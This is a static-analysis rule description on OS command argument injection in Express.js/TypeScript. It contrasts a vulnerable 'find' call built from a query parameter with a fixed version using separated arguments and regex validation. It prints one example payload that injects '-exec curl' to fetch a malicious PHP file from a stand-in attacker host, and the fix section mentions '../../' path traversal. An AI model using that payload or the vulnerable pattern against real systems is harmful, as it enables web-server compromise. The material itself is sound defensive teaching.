# OS commands should not be vulnerable to argument injection attacks

**Key:** `tssecurity:S5883`
**Type:** VULNERABILITY
**Severity:** MINOR
**Status:** READY
**Language:** TypeScript
**Scope:** MAIN
**Repository:** tssecurity

**Clean Code Attribute:** COMPLETE (INTENTIONAL)

## Impacts

- **SECURITY**: LOW

**Tags:** `cwe`

## Resources

### Documentation

  - OWASP - [OS Command Injection Defense
  Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/OS_Command_Injection_Defense_Cheat_Sheet.html)

  - GTFOBins - [list of Unix binaries that can be used to bypass local security restrictions](https://gtfobins.github.io/#+shell)

  - LOLBAS - [list of Windows binaries that can be used to bypass local security restrictions](https://lolbas-project.github.io/#)

### Standards

  - OWASP - [Top 10 2021 Category A3 - Injection](https://owasp.org/Top10/A03_2021-Injection/)

  - OWASP - [Top 10 2017 Category A1 - Injection](https://owasp.org/www-project-top-ten/2017/A1_2017-Injection)

  - CWE - [CWE-20 - Improper Input Validation](https://cwe.mitre.org/data/definitions/20)

  - CWE - [CWE-88 - Argument Injection or Modification](https://cwe.mitre.org/data/definitions/88)

  - STIG Viewer - [Application Security and
  Development: V-222609](https://stigviewer.com/stigs/application_security_and_development/2024-12-06/finding/V-222609) - The application must not be subject to input handling vulnerabilities.

## Root Cause

OS command argument injections occur when applications allow the execution of operating system commands from untrusted data but the untrusted data
is limited to the arguments.
  

  It is not possible to directly inject arbitrary commands that compromise the underlying operating system, but the behavior of the executed command
  still might be influenced in a way that allows to expand access, for example, execution of arbitrary commands. The security of the application
  depends on the behavior of the application that is executed.

### What is the potential impact?

An attacker exploiting an arguments injection vulnerability will be able to add arbitrary argument to a system binary call. Depending on the
command the parameters are added to, this might lead to arbitrary command execution.

The impact depends on the access control measures taken on the target system OS. In the worst-case scenario, the process runs with root privileges,
and therefore any OS commands or programs may be affected.

Below are some real-world scenarios that illustrate some impacts of an attacker exploiting the vulnerability.

#### Denial of service and data leaks

In this scenario, the attack aims to disrupt the organization’s activities and profit from data leaks.

An attacker could, for example:

  - download the internal server’s data, most likely to sell it

  - modify data, send malware

  - stop services or exhaust resources (with fork bombs for example)

This threat is particularly insidious if the attacked organization does not maintain a disaster recovery plan (DRP).

#### Root privilege escalation and pivot

In this scenario, the attacker can do everything described in the previous section. The difference is that the attacker also manages to elevate
their privileges to an administrative level and attacks other servers.

Here, the impact depends on how much the target company focuses on its Defense In Depth. For example, the entire infrastructure can be compromised
by a combination of OS injections and **misconfiguration** of:

  - Docker or Kubernetes clusters

  - cloud services

  - network firewalls and routing

  - OS access control

## How To Fix (Express.js)

The following code uses the `find` command and expects the user to enter the name of a file to find on the system.

It is vulnerable to argument injection because untrusted data is inserted in the arguments of a process call without prior validation or
sanitization.
  

  Here, the application ignores that a user-submitted parameter might contain special characters that will tamper with the expected system command
  behavior.

In this particular case, an attacker might add arbitrary arguments to the `find` command for malicious purposes. For example, the
following payload will download malicious software on the application’s hosting server.

```

 -exec curl -o /var/www/html/ http://evil.example.org/malicious.php ;

```

#### Noncompliant code example

```

async function (req, res) {
    await execa.command('find /tmp/images/' + req.query.id); // Noncompliant
}

```

#### Compliant solution

```

async function (req, res) {
    const file = req.query.file;
    if (file && file.match(/^[A-Z]+$/i)) {
        await execa('find', ['/tmp/images/' + file]);
    } else {
        await execa('find', ['/tmp/images/']);
    }
}

```

### How does this work?

Allowing users to insert data in operating system commands generally creates more problems than it solves.

Anything that can be done via operating system commands can usually be done via a language’s native SDK.
  

  Therefore, our suggestion is to avoid using OS commands in the first place.

When this is not possible, strict measures should be applied to ensure a secure implementation.

The proposed compliant solution makes use of the `execa` method. This one separates the command to run from the arguments passed to it.
It also ensures that all arguments passed to the executed command are properly escaped. That way, an attacker with control over a command parameter
will not be able to inject arbitrary new ones.

While this reduces the chances for an attacker to identify an exploitation payload, the highest security level will only be reached by adding an
additional validation layer.

In the current example, an attacker with control over the first parameter of the `find` command could still be able to inject special
file path characters in it. Indeed, passing `../../` string as a parameter would force the `find` command to crawl the whole
file system. This could lead to a denial of service or sensitive data exposure.

Here, adding a regular-expression-based validation on the user-controled value prevents this kind of issue. It ensures that the user-submitted
parameter contains a harmless value.
